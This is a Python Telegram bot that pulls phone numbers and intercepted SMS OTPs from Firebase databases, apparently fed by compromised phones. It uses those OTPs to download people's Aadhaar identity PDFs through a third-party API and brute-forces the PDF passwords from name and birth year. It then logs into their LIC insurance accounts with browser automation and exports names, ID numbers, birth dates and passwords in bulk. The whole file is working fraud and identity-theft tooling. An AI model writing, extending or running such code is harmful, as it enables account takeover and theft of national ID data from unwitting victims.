import asyncio, csv, html, io, json, os, random, re, time
from dataclasses import dataclass

import aiohttp, httpx
from aiogram import Bot, Dispatcher, F, Router
from aiogram.client.default import DefaultBotProperties
from aiogram.filters import Command, CommandStart
from aiogram.types import (BufferedInputFile, CallbackQuery, InlineKeyboardMarkup,
                           Message)
from aiogram.utils.keyboard import InlineKeyboardBuilder
from dotenv import load_dotenv
from playwright.async_api import async_playwright
from pypdf import PdfReader

load_dotenv()

BOT_TOKEN   = os.getenv("BOT_TOKEN", "")
ADMIN_IDS   = {int(x) for x in os.getenv("ADMIN_IDS", "").split(",") if x.strip()}
DB_PATH     = os.getenv("DB_PATH", "bot.db")
PDF_DIR     = os.getenv("PDF_DIR", "pdfs")
CONCURRENCY = int(os.getenv("CONCURRENCY", "2"))
OTP_TIMEOUT = int(os.getenv("OTP_TIMEOUT", "180"))
SNAPSHOT_S  = int(os.getenv("SNAPSHOT_S", "60"))

LIC_URL = "https://ebiz.licindia.in/D2CPM/#Login"

# ---------------- state ----------------
router = Router()
router.message.filter(F.from_user.id.in_(ADMIN_IDS))
router.callback_query.filter(F.from_user.id.in_(ADMIN_IDS))

PENDING: dict[int, dict] = {}
ACTIVE:  dict[int, int]  = {}
CACHE:   dict[int, dict] = {}
QUEUES:  dict[tuple, asyncio.Queue] = {}
STREAMS: dict[int, asyncio.Task] = {}
STOP:    dict[int, bool] = {}
CAPTCHA: dict[int, asyncio.Future] = {}
SEM = asyncio.Semaphore(CONCURRENCY)

def esc(s): return html.escape(str(s or ""))
def B(): return Bot.get_current()

# ---------------- db ----------------
import sqlite3
_conn = None
def db():
    global _conn
    if _conn is None:
        _conn = sqlite3.connect(DB_PATH, check_same_thread=False)
        _conn.row_factory = sqlite3.Row
        _conn.execute("PRAGMA journal_mode=WAL")
    return _conn

def init_db():
    os.makedirs(PDF_DIR, exist_ok=True)
    os.makedirs(os.path.dirname(DB_PATH) or ".", exist_ok=True)
    db().executescript("""
    CREATE TABLE IF NOT EXISTS settings(k TEXT PRIMARY KEY, v TEXT);
    CREATE TABLE IF NOT EXISTS sources(
        id INTEGER PRIMARY KEY AUTOINCREMENT, admin_id INTEGER, url TEXT,
        token TEXT, map_json TEXT, created REAL);
    CREATE TABLE IF NOT EXISTS devices(
        id INTEGER PRIMARY KEY AUTOINCREMENT, src INTEGER, did TEXT,
        raw TEXT, phone TEXT, otp TEXT, otp_ts REAL,
        aadhaar_status TEXT DEFAULT 'new', name TEXT, aadhaar_no TEXT,
        dob TEXT, gender TEXT, pwd TEXT, eid TEXT, pdf TEXT,
        lic_status TEXT DEFAULT 'new', lic_note TEXT, updated REAL,
        UNIQUE(src, did));
    """)
    db().commit()

def cfg_get(k, d=None):
    r = db().execute("SELECT v FROM settings WHERE k=?", (k,)).fetchone()
    return r["v"] if r else d

def cfg_set(k, v):
    db().execute("INSERT INTO settings(k,v) VALUES(?,?) ON CONFLICT(k) DO UPDATE SET v=?", (k, v, v))
    db().commit()

def add_source(aid, url, token=None):
    cur = db().execute("INSERT INTO sources(admin_id,url,token,created) VALUES(?,?,?,?)",
                       (aid, url, token, time.time()))
    db().commit(); return cur.lastrowid

def sources(aid=None):
    q = "SELECT * FROM sources" + ("" if aid is None else " WHERE admin_id=?")
    return db().execute(q, () if aid is None else (aid,)).fetchall()

def set_map(sid, mp):
    db().execute("UPDATE sources SET map_json=? WHERE id=?", (json.dumps(mp), sid)); db().commit()

def get_map(sid):
    r = db().execute("SELECT map_json FROM sources WHERE id=?", (sid,)).fetchone()
    return json.loads(r["map_json"]) if r and r["map_json"] else None

def upsert_device(src, did, raw, phone, otp):
    now = time.time()
    db().execute("""INSERT INTO devices(src,did,raw,phone,otp,otp_ts,updated) VALUES(?,?,?,?,?,?,?)
        ON CONFLICT(src,did) DO UPDATE SET raw=excluded.raw,
        phone=COALESCE(excluded.phone, devices.phone),
        otp=CASE WHEN excluded.otp IS NOT NULL AND excluded.otp<>devices.otp
                 THEN excluded.otp ELSE devices.otp END,
        otp_ts=CASE WHEN excluded.otp IS NOT NULL AND excluded.otp<>devices.otp
                 THEN excluded.otp_ts ELSE devices.otp_ts END,
        updated=excluded.updated""",
        (src, did, json.dumps(raw), phone, otp, now if otp else None, now))
    db().commit()

def dev(rowid):
    return db().execute("SELECT * FROM devices WHERE id=?", (rowid,)).fetchone()

def devs(src, limit=1, offset=0, status=None):
    q = "SELECT * FROM devices WHERE src=?"
    a = [src]
    if status: q += f" AND aadhaar_status IN ({','.join('?'*len(status))})"; a += status
    q += " ORDER BY id LIMIT ? OFFSET ?"; a += [limit, offset]
    return db().execute(q, a).fetchall()

def save_aadhaar(rowid, **kw):
    cols = ",".join(f"{k}=?" for k in kw)
    db().execute(f"UPDATE devices SET {cols}, updated=? WHERE id=?", (*kw.values(), time.time(), rowid))
    db().commit()

def save_lic(rowid, st, note=""):
    db().execute("UPDATE devices SET lic_status=?, lic_note=?, updated=? WHERE id=?",
                 (st, note, time.time(), rowid))
    db().commit()

# ---------------- firebase ----------------
PHONE_RX = re.compile(r"^[6-9]\d{9}$")
OTP_RX   = re.compile(r"^\d{4,8}$")

class FB:
    def __init__(self, url, token=None): self.url, self.token = url.rstrip("/"), token
    def _p(self, **e):
        if self.token: e["auth"] = self.token
        return e
    async def validate(self):
        try:
            async with aiohttp.ClientSession() as s:
                async with s.get(f"{self.url}/.json", params=self._p(shallow="true", limitToFirst="5"),
                                 timeout=aiohttp.ClientTimeout(total=25)) as r:
                    if r.status != 200: return False, f"HTTP {r.status}"
                    await r.json(content_type=None); return True, "ok"
        except Exception as e: return False, str(e)[:120]
    async def snapshot(self):
        async with aiohttp.ClientSession() as s:
            async with s.get(f"{self.url}/.json", params=self._p(),
                             timeout=aiohttp.ClientTimeout(total=60)) as r:
                if r.status != 200: raise RuntimeError(f"HTTP {r.status}")
                return await r.json(content_type=None) or {}
    async def stream(self, cb):
        back = 3
        while True:
            try:
                async with aiohttp.ClientSession() as s:
                    async with s.get(f"{self.url}/.json", params=self._p(),
                                     headers={"Accept": "text/event-stream"},
                                     timeout=aiohttp.ClientTimeout(total=None, sock_read=180)) as r:
                        if r.status != 200: raise RuntimeError("bad status")
                        back, ev = 3, None
                        async for line in r.content:
                            t = line.decode("utf-8", "ignore").strip()
                            if t.startswith("event:"): ev = t[6:].strip()
                            elif t.startswith("data:"):
                                try: pl = json.loads(t[5:])
                                except Exception: continue
                                if pl is None: continue
                                await cb(ev, pl.get("path", "/"), pl.get("data"))
            except asyncio.CancelledError: raise
            except Exception:
                await asyncio.sleep(back); back = min(back * 2, 60)

def detect_map(root):
    ph, ot = {}, {}
    for d in (root or {}).values():
        if not isinstance(d, dict): continue
        for k, v in d.items():
            sv = str(v).strip()
            if PHONE_RX.match(sv): ph[k] = ph.get(k, 0) + 1
            elif OTP_RX.match(sv): ot[k] = ot.get(k, 0) + 1
    if not ph: return None
    pk = max(ph, key=ph.get); ot.pop(pk, None)
    return {"phone": pk, "otp": max(ot, key=ot.get) if ot else None}

def extract(rec, mp):
    if not isinstance(rec, dict) or not mp: return None, None
    p = str(rec.get(mp.get("phone") or "", "")).strip()
    o = str(rec.get(mp.get("otp") or "", "")).strip()
    return (p if PHONE_RX.match(p) else None), (o if OTP_RX.match(o) else None)

async def ingest(src, did, rec):
    mp = get_map(src)
    if not mp: return
    phone, otp = extract(rec, mp)
    old = db().execute("SELECT otp FROM devices WHERE src=? AND did=?", (src, did)).fetchone()
    upsert_device(src, did, rec, phone, otp)
    if otp and (not old or old["otp"] != otp):
        QUEUES.setdefault((src, did), asyncio.Queue()).put_nowait(otp)

async def on_event(src, ev, path, data):
    parts = [x for x in path.split("/") if x]
    cache = CACHE.setdefault(src, {})
    if ev == "put" and not parts:
        cache.clear()
        for d, r in (data or {}).items(): await ingest(src, d, r)
        return
    if not parts: return
    did = parts[0]
    if len(parts) == 1:
        if data is None: cache.pop(did, None)
        else: cache[did] = data; await ingest(src, did, data)
        return
    rec = cache.setdefault(did, {})
    if len(parts) == 2 and ev == "put":
        rec.pop(parts[1], None) if data is None else rec.__setitem__(parts[1], data)
        await ingest(src, did, rec)

async def snapshot_loop(src, url, token):
    fs = FB(url, token)
    while True:
        try:
            root = await fs.snapshot(); CACHE[src] = {}
            for d, r in root.items(): await ingest(src, d, r)
        except Exception: pass
        await asyncio.sleep(SNAPSHOT_S)

async def start_stream(src, url, token):
    if src in STREAMS and not STREAMS[src].done(): return
    async def cb(e, p, d): await on_event(src, e, p, d)
    STREAMS[src] = asyncio.create_task(FB(url, token).stream(cb))
    asyncio.create_task(snapshot_loop(src, url, token))

# ---------------- aadhaar ----------------
RX = {"aadhaar": r"\b(\d{4}\s?\d{4}\s?\d{4})\b",
      "dob": r"(?:DOB|Date of Birth|जन्म)[^\d]{0,12}(\d{2}[/-]\d{2}[/-]\d{4})",
      "gender": r"\b(Male|Female|Transgender|पुरुष|महिला)\b",
      "name": r"(?:Name|नाम)\s*[:\-]?\s*\n\s*([A-Z][A-Za-z .]{2,40})"}

@dataclass
class Res:
    status: str = "fail"; name: str = ""; aadhaar: str = ""; dob: str = ""
    gender: str = ""; eid: str = ""; pwd: str = ""; pdf: bytes = b""; err: str = ""

def _j(r):
    try: return r.json()
    except Exception: return {"detail": r.text[:160]}

async def _post(cl, path, body):
    for i in range(3):
        async with SEM:
            r = await cl.post(f"{cfg_get('api_url','https://vaultxpanel.tech/aadhaar').rstrip('/')}{path}",
                              json=body, headers={"X-API-Key": cfg_get("api_key", "JOIN_@numinfobymahesh")},
                              timeout=httpx.Timeout(45))
            await asyncio.sleep(random.uniform(0.5, 1.1))
        if r.status_code < 500 and r.status_code != 429: return r
        await asyncio.sleep(2 ** i)
    return r

def _unlock(pdf, name):
    rd = PdfReader(io.BytesIO(pdf), strict=False)
    if not rd.is_encrypted: return rd, "", ""
    a = re.sub(r"[^A-Za-z]", "", name).upper()
    for n in (4, 3, 5):
        if len(a) >= n:
            for y in range(1900, 2021):
                if rd.decrypt(f"{a[:n]}{y}"): return rd, f"{a[:n]}{y}", str(y)
    raise ValueError("password not matched")

def _parse(t):
    o = {}
    for k, rx in RX.items():
        m = re.search(rx, t, re.I); o[k] = m.group(1).strip() if m else ""
    o["aadhaar"] = re.sub(r"\s", "", o["aadhaar"]); return o

async def aadhaar_download(rowid):
    d = dev(rowid); res = Res()
    if not d or not d["phone"]: res.err = "phone missing"; return res
    q = QUEUES.setdefault((d["src"], d["did"]), asyncio.Queue())
    while not q.empty(): q.get_nowait()
    async def wotp():
        try: return await asyncio.wait_for(q.get(), OTP_TIMEOUT)
        except asyncio.TimeoutError: return None
    async with httpx.AsyncClient() as cl:
        r = await _post(cl, "/api/v1/init-phase1", {"mobile_number": d["phone"]})
        pid = _j(r).get("process_id")
        if not pid: res.err = f"init: {_j(r).get('detail')}"; return res
        o1 = await wotp()
        if not o1: res.err, res.status = "OTP1 timeout", "expire"; return res
        r = await _post(cl, "/api/v1/verify-phase1", {"process_id": pid, "otp1": o1})
        j = _j(r)
        if "original_name" not in j: res.err = f"p1: {j.get('detail')}"; return res
        res.name, res.eid = j["original_name"], j.get("eid_number", "")
        o2 = await wotp()
        if not o2: res.err, res.status = "OTP2 timeout", "expire"; return res
        r = await _post(cl, "/api/v1/verify-phase2", {"process_id": pid, "otp2": o2})
        if r.status_code != 200 or not r.content.startswith(b"%PDF"):
            res.err = f"p2: {_j(r).get('detail')}"; return res
        try:
            rd, pwd, year = _unlock(r.content, res.name)
            f = _parse("\n".join((p.extract_text() or "") for p in rd.pages[:3]))
        except Exception as e:
            res.err = f"unlock: {e}"; return res
        res.status, res.pdf, res.pwd = "ok", r.content, pwd
        res.aadhaar, res.gender = f["aadhaar"], f["gender"].title()
        res.dob = f["dob"] or (f"01/01/{year}" if year else "")
        safe = re.sub(r"[^A-Za-z0-9]", "", res.name) or d["did"]
        path = os.path.join(PDF_DIR, f"{safe}_{res.aadhaar or d['did']}.pdf")
        open(path, "wb").write(res.pdf)
        save_aadhaar(rowid, aadhaar_status="ok", name=res.name, aadhaar_no=res.aadhaar,
                     dob=res.dob, gender=res.gender, pwd=res.pwd, eid=res.eid, pdf=path)
        return res

# ---------------- LIC (OTP login) ----------------
LIC_SEL = {"otp_tab": ["text=Login with OTP", "text=Login with OTP / User ID",
                       "a:has-text('OTP')", "#otpTab"],
           "mobile": ["#userId", "input[name='userId']", "input[placeholder*='obile' i]"],
           "dob": ["#dob", "input[name='dob']", "input[placeholder*='DOB' i]",
                   "input[placeholder*='Birth' i]"],
           "otp": ["#otp", "input[name='otp']", "input[placeholder*='OTP' i]"],
           "captcha": ["#captcha", "input[name='captcha']", "input[placeholder*='aptcha' i]"],
           "submit": ["#login", "button[type='submit']", "text=Login", "text=Submit"]}

def norm_dob(s):
    s = (s or "").strip()
    m = re.match(r"(\d{2})[/-](\d{2})[/-](\d{4})", s)
    if m: return f"{m.group(1)}/{m.group(2)}/{m.group(3)}"
    m = re.match(r"(\d{4})$", s)
    if m: return f"01/01/{m.group(1)}"
    return ""

async def _click(pg, sels):
    for s in sels:
        try:
            l = pg.locator(s).first
            if await l.count(): await l.click(); return True
        except Exception: pass
    return False

async def _fill(pg, sels, val):
    for s in sels:
        try:
            l = pg.locator(s).first
            if await l.count(): await l.fill(val); return True
        except Exception: pass
    return False

async def lic_check(rowid, solver=None):
    d = dev(rowid)
    if not d: return "error", "device missing"
    dob = norm_dob(d["dob"])
    if not d["phone"] or not dob: return "error", "phone/dob missing"
    q = QUEUES.setdefault((d["src"], d["did"]), asyncio.Queue())
    while not q.empty(): q.get_nowait()

    async with async_playwright() as p:
        br = await p.chromium.launch(headless=True, args=["--no-sandbox"])
        pg = await (await br.new_context()).new_page()
        try:
            await pg.goto(LIC_URL, timeout=60000, wait_until="domcontentloaded")
            await pg.wait_for_timeout(2500)
            await _click(pg, LIC_SEL["otp_tab"])
            await pg.wait_for_timeout(1200)
            if not await _fill(pg, LIC_SEL["mobile"], d["phone"]): return "error", "mobile field"
            if not await _fill(pg, LIC_SEL["dob"], dob): return "error", "dob field"
            if solver:
                cap = await solver(await pg.screenshot())
                if cap: await _fill(pg, LIC_SEL["captcha"], cap)
            await _click(pg, LIC_SEL["submit"])
            await pg.wait_for_timeout(5000)
            body = (await pg.inner_text("body")).lower()

            if any(w in body for w in ("not registered", "not exist", "no record", "invalid dob",
                                       "dob not", "does not match")):
                return "no_match", body[:140].replace("\n", " ")

            try:
                otp = await asyncio.wait_for(q.get(), OTP_TIMEOUT)
            except asyncio.TimeoutError:
                return "error", "LIC OTP firebase me nahi aaya"
            if not await _fill(pg, LIC_SEL["otp"], otp): return "error", "otp field"
            await _click(pg, LIC_SEL["submit"])
            await pg.wait_for_timeout(6000)
            body = (await pg.inner_text("body")).lower()
            if any(w in body for w in ("logout", "dashboard", "my policy", "policy status", "welcome")):
                return "ok", "logged in"
            if any(w in body for w in ("invalid", "incorrect", "not match", "wrong", "expired")):
                return "no_match", body[:140].replace("\n", " ")
            return "no_match", "session marker nahi mila"
        except Exception as e:
            return "error", str(e)[:140]
        finally:
            await br.close()

# ---------------- keyboards ----------------
def kb(rows): 
    b = InlineKeyboardBuilder()
    for r in rows:
        for t, c in r: b.button(text=t, callback_data=c)
    b.adjust(*[len(r) for r in rows]); return b.as_markup()

def menu_kb():
    return kb([[("📡 Firebase Sources", "src:list"), ("📱 Devices", "dev:0")],
               [("⚡ Bulk Aadhaar", "bulk:aa"), ("🏦 Bulk LIC Check", "bulk:lic")],
               [("📤 Export CSV", "exp"), ("⚙️ Settings", "set")]])

def src_kb(sid):
    return kb([[("✅ Activate", f"src:use:{sid}"), ("🔍 Probe", f"src:probe:{sid}")],
               [("🗑 Delete", f"src:del:{sid}"), ("⬅️ Back", "src:list")]])

def dev_kb(rowid, idx):
    return kb([[("🔓 Aadhaar Fetch", f"dl:{rowid}"), ("🏦 LIC Check", f"lc:{rowid}")],
               [("⬅️", f"dev:{max(idx-1,0)}"), ("🔄", f"dev:{idx}"), ("➡️", f"dev:{idx+1}")],
               [("🏠 Menu", "menu")]])

def dev_text(d):
    st = {"new": "🆕", "ok": "✅", "fail": "❌", "expire": "⌛", "run": "⏳"}.get(d["aadhaar_status"], "•")
    lc = {"new": "—", "ok": "🟢 LOGIN OK", "no_match": "🔴 MATCH NAHI",
          "error": "⚠️ ERROR", "run": "⏳"}.get(d["lic_status"], d["lic_status"])
    return (f"🆔 <code>{esc(d['did'])}</code>\n📱 <code>{esc(d['phone'] or '—')}</code>\n"
            f"🔑 OTP: <code>{esc(d['otp'] or '—')}</code>\n{st} {d['aadhaar_status']}\n"
            f"👤 {esc(d['name'] or '—')}\n🪪 {esc(d['aadhaar_no'] or '—')}\n"
            f"🎂 {esc(d['dob'] or '—')}\n🏦 {lc}")

# ---------------- handlers ----------------
@router.message(CommandStart())
async def h_start(m: Message):
    PENDING.pop(m.from_user.id, None)
    await m.answer("🔐 <b>Aadhaar + LIC Console</b>\n\nNeeche se chunein:", reply_markup=menu_kb())

@router.message(Command("menu"))
async def h_menu(m: Message): await m.answer("🏠 Menu", reply_markup=menu_kb())

@router.callback_query(F.data == "menu")
async def c_menu(c: CallbackQuery): await c.message.edit_text("🏠 Menu", reply_markup=menu_kb())

@router.callback_query(F.data == "set")
async def c_set(c: CallbackQuery):
    a = cfg_get("api_url", "https://vaultxpanel.tech/aadhaar")
    await c.message.edit_text(
        f"⚙️ <b>Settings</b>\n\n🔗 API: <code>{esc(a)}</code>\n"
        f"⏱ OTP timeout: {OTP_TIMEOUT}s · 🔀 concurrency: {CONCURRENCY}",
        reply_markup=kb([[("🔑 API URL + Key", "set:api"), ("🧩 LIC Debug", "set:lic")],
                         [("🏠 Menu", "menu")]]))

@router.callback_query(F.data == "set:api")
async def c_setapi(c: CallbackQuery):
    PENDING[c.from_user.id] = {"st": "api"}
    await c.message.edit_text("🔑 Format bhejein:\n<code>URL | API_KEY</code>")

@router.callback_query(F.data == "set:lic")
async def c_licdebug(c: CallbackQuery):
    await c.message.edit_text("🧪 LIC page dump ban raha hai...")
    async with async_playwright() as p:
        br = await p.chromium.launch(headless=True, args=["--no-sandbox"])
        pg = await (await br.new_context()).new_page()
        await pg.goto(LIC_URL, timeout=60000); await pg.wait_for_timeout(3000)
        h = (await pg.content()).encode()
        await br.close()
    await c.message.answer_document(BufferedInputFile(h, "lic.html"), caption="HTML bhejo, selectors fix karunga.")

# sources
@router.callback_query(F.data == "src:list")
async def c_srcs(c: CallbackQuery):
    rows = sources(c.from_user.id)
    txt = "📡 <b>Sources</b>\n\n"
    for s in rows:
        mark = "▶️ " if ACTIVE.get(c.from_user.id) == s["id"] else ""
        txt += f"{mark}<code>{esc(s['url'])}</code>\n"
    if not rows: txt += "Koi source nahi."
    await c.message.edit_text(txt, reply_markup=kb([[("➕ Add Firebase", "src:add")]] +
                                                   ([[(f"#{s['id']}", f"src:open:{s['id']}")] for s in rows]) +
                                                   [[("🏠 Menu", "menu")]]))

@router.callback_query(F.data == "src:add")
async def c_add(c: CallbackQuery):
    PENDING[c.from_user.id] = {"st": "url"}
    await c.message.edit_text("📡 Firebase DB URL bhejein:\n<code>https://xxx-default-rtdb.firebaseio.com</code>")

@router.callback_query(F.data.startswith("src:open:"))
async def c_open(c: CallbackQuery):
    sid = int(c.data.split(":")[2])
    s = [x for x in sources(c.from_user.id) if x["id"] == sid][0]
    await c.message.edit_text(f"📡 <code>{esc(s['url'])}</code>\nmap: {esc(s['map_json'] or '—')}",
                              reply_markup=src_kb(sid))

@router.callback_query(F.data.startswith("src:use:"))
async def c_use(c: CallbackQuery):
    sid = int(c.data.split(":")[2])
    s = [x for x in sources(c.from_user.id) if x["id"] == sid][0]
    ACTIVE[c.from_user.id] = sid
    await start_stream(sid, s["url"], s["token"])
    await c.message.edit_text(f"✅ Active: <code>{esc(s['url'])}</code>", reply_markup=menu_kb())

@router.callback_query(F.data.startswith("src:probe:"))
async def c_probe(c: CallbackQuery):
    sid = int(c.data.split(":")[2])
    s = [x for x in sources(c.from_user.id) if x["id"] == sid][0]
    await c.message.edit_text("🔍 Probing...")
    try:
        root = await FB(s["url"], s["token"]).snapshot()
    except Exception as e:
        return await c.message.edit_text(f"❌ {esc(e)}", reply_markup=src_kb(sid))
    mp = detect_map(root)
    if not mp: return await c.message.edit_text("⚠️ phone field nahi mili.", reply_markup=src_kb(sid))
    set_map(sid, mp); await start_stream(sid, s["url"], s["token"])
    await c.message.edit_text(f"✅ {len(root)} devices · phone=<code>{mp['phone']}</code> otp=<code>{mp['otp']}</code>",
                              reply_markup=src_kb(sid))

@router.callback_query(F.data.startswith("src:del:"))
async def c_del(c: CallbackQuery):
    sid = int(c.data.split(":")[2])
    db().execute("DELETE FROM sources WHERE id=?", (sid,)); db().commit()
    await c.message.edit_text("🗑 Deleted.", reply_markup=menu_kb())

# devices
@router.callback_query(F.data.startswith("dev:"))
async def c_dev(c: CallbackQuery):
    idx = int(c.data.split(":")[1]) if c.data.split(":")[1].isdigit() else 0
    sid = ACTIVE.get(c.from_user.id)
    if not sid: return await c.answer("Source activate karein", show_alert=True)
    rows = devs(sid, 1, idx)
    if not rows: return await c.message.edit_text("List khali.", reply_markup=menu_kb())
    await c.message.edit_text(dev_text(rows[0]), reply_markup=dev_kb(rows[0]["id"], idx))

@router.callback_query(F.data.startswith("dl:"))
async def c_dl(c: CallbackQuery):
    rid = int(c.data.split(":")[1])
    await c.message.edit_text("⏳ Fetching Aadhaar...")
    res = await aadhaar_download(rid)
    d = dev(rid)
    if res.status != "ok":
        save_aadhaar(rid, aadhaar_status=res.status)
        return await c.message.edit_text(f"❌ <code>{esc(d['did'])}</code>\n{esc(res.err)}",
                                         reply_markup=dev_kb(rid, 0))
    await c.message.answer_document(
        BufferedInputFile(res.pdf, f"{res.name}_Aadhaar.pdf"),
        caption=(f"✅ <b>PDF UNLOCKED SUCCESSFULLY!</b>\n👤 <code>{esc(res.name)}</code>\n"
                 f"🆔 <code>{esc(res.eid)}</code>\n📱 <code>{esc(d['phone'])}</code>\n"
                 f"🔑 <code>{esc(res.pwd)}</code>\n🪪 <code>{esc(res.aadhaar)}</code>\n"
                 f"🎂 <code>{esc(res.dob)}</code>\n⚧ {esc(res.gender)}\n"
                 f"🆔 device: <code>{esc(d['did'])}</code>"))
    await c.message.edit_text(dev_text(dev(rid)), reply_markup=dev_kb(rid, 0))

@router.callback_query(F.data.startswith("lc:"))
async def c_lc(c: CallbackQuery):
    rid = int(c.data.split(":")[1])
    d = dev(rid)
    if not d["dob"]: return await c.answer("Pehle Aadhaar fetch karein", show_alert=True)
    await c.message.edit_text("🏦 LIC check...")
    async def solver(shot):
        f = asyncio.get_running_loop().create_future(); CAPTCHA[c.from_user.id] = f
        await c.message.answer_photo(BufferedInputFile(shot, "cap.png"), caption="🧩 CAPTCHA type karein")
        try: return await asyncio.wait_for(f, 120)
        except asyncio.TimeoutError: return None
    st, note = await lic_check(rid, solver)
    save_lic(rid, st, note)
    await c.message.edit_text(f"{dev_text(dev(rid))}\n\n📝 {esc(note)}", reply_markup=dev_kb(rid, 0))

@router.message(F.photo | F.text)
async def h_text(m: Message):
    st = PENDING.pop(m.from_user.id, None)
    if st and st["st"] == "api":
        u, _, k = (m.text or "").partition("|")
        if not u.strip(): return await m.answer("Format galat.")
        cfg_set("api_url", u.strip()); cfg_set("api_key", k.strip())
        return await m.answer("✅ API set.", reply_markup=menu_kb())
    if st and st["st"] == "url":
        url = (m.text or "").strip()
        if not url.startswith("http"): return await m.answer("❌ URL http se shuru karein.")
        ok, msg = await FB(url).validate()
        if not ok: return await m.answer(f"❌ Connect fail: <code>{esc(msg)}</code>")
        sid = add_source(m.from_user.id, url.rstrip("/"))
        root = await FB(url).snapshot()
        mp = detect_map(root)
        if mp: set_map(sid, mp); await start_stream(sid, url, None)
        ACTIVE[m.from_user.id] = sid
        return await m.answer(f"✅ Connected · {len(root)} devices" if mp else "⚠️ phone field nahi mili.",
                              reply_markup=menu_kb())
    f = CAPTCHA.pop(m.from_user.id, None)
    if f and not f.done(): return f.set_result((m.text or "").strip())
    await m.answer("🏠 Menu", reply_markup=menu_kb())

# bulk
@router.callback_query(F.data == "bulk:aa")
async def c_baa(c: CallbackQuery):
    sid = ACTIVE.get(c.from_user.id)
    if not sid: return await c.answer("Source activate karein", show_alert=True)
    rows = [d for d in devs(sid, 5000) if d["phone"] and d["aadhaar_status"] in ("new", "fail", "expire")]
    if not rows: return await c.message.edit_text("Pending kuch nahi.", reply_markup=menu_kb())
    await c.message.edit_text(f"⚡ {len(rows)} numbers queue me...", reply_markup=kb([[("⏹ Stop", "stop")]]))
    STOP[c.from_user.id] = False
    ok = bad = 0
    for i, d in enumerate(rows, 1):
        if STOP.get(c.from_user.id): break
        try:
            await c.message.edit_text(f"⚡ {i}/{len(rows)} · ✅{ok} ❌{bad}\n<code>{esc(d['phone'])}</code>",
                                      reply_markup=kb([[("⏹ Stop", "stop")]]))
        except Exception: pass
        res = await aadhaar_download(d["id"])
        if res.status == "ok":
            ok += 1
            await c.message.answer_document(
                BufferedInputFile(res.pdf, f"{res.name}_Aadhaar.pdf"),
                caption=(f"✅ <b>{esc(res.name)}</b>\n🪪 <code>{esc(res.aadhaar)}</code> · 🎂 {esc(res.dob)}\n"
                         f"📱 {esc(d['phone'])} · 🆔 <code>{esc(d['did'])}</code>"))
        else:
            bad += 1; save_aadhaar(d["id"], aadhaar_status=res.status)
    await c.message.answer(f"🏁 Done · ✅{ok} ❌{bad}", reply_markup=menu_kb())

@router.callback_query(F.data == "bulk:lic")
async def c_blic(c: CallbackQuery):
    sid = ACTIVE.get(c.from_user.id)
    if not sid: return await c.answer("Source activate karein", show_alert=True)
    rows = [d for d in devs(sid, 5000) if d["dob"] and d["lic_status"] in ("new", "error")]
    if not rows: return await c.message.edit_text("LIC pending kuch nahi.", reply_markup=menu_kb())
    await c.message.edit_text(f"🏦 {len(rows)} LIC checks...", reply_markup=kb([[("⏹ Stop", "stop")]]))
    STOP[c.from_user.id] = False
    ok, bad = [], []
    for i, d in enumerate(rows, 1):
        if STOP.get(c.from_user.id): break
        st, note = await lic_check(d["id"])
        save_lic(d["id"], st, note)
        (ok if st == "ok" else bad).append(d)
        if i % 3 == 0:
            try: await c.message.edit_text(f"🏦 {i}/{len(rows)} · 🟢{len(ok)} 🔴{len(bad)}",
                                           reply_markup=kb([[("⏹ Stop", "stop")]]))
            except Exception: pass
    rep = "🏁 <b>LIC Report</b>\n\n🟢 <b>LOGIN OK</b>\n"
    rep += "\n".join(f"• {esc(x['phone'])} · <code>{esc(x['did'])}</code>" for x in ok) or "—"
    rep += "\n\n🔴 <b>MATCH NAHI</b>\n"
    rep += "\n".join(f"• {esc(x['phone'])} · <code>{esc(x['did'])}</code>" for x in bad) or "—"
    await c.message.answer(rep, reply_markup=menu_kb())

@router.callback_query(F.data == "stop")
async def c_stop(c: CallbackQuery):
    STOP[c.from_user.id] = True
    await c.answer("Ruk raha hai...")

@router.callback_query(F.data == "exp")
async def c_exp(c: CallbackQuery):
    sid = ACTIVE.get(c.from_user.id)
    if not sid: return await c.answer("Source activate karein", show_alert=True)
    buf = io.StringIO(); w = csv.writer(buf)
    w.writerow(["device_id", "phone", "name", "aadhaar", "dob", "gender", "password",
                "aadhaar_status", "lic_status", "lic_note"])
    for d in devs(sid, 100000):
        w.writerow([d["did"], d["phone"], d["name"], d["aadhaar_no"], d["dob"],
                    d["gender"], d["pwd"], d["aadhaar_status"], d["lic_status"], d["lic_note"]])
    await c.message.answer_document(BufferedInputFile(buf.getvalue().encode(), "report.csv"))

async def main():
    init_db()
    bot = Bot(BOT_TOKEN, default=DefaultBotProperties(parse_mode="HTML"))
    dp = Dispatcher(); dp.include_router(router)
    for s in sources():
        if get_map(s["id"]): await start_stream(s["id"], s["url"], s["token"])
    print("bot up")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
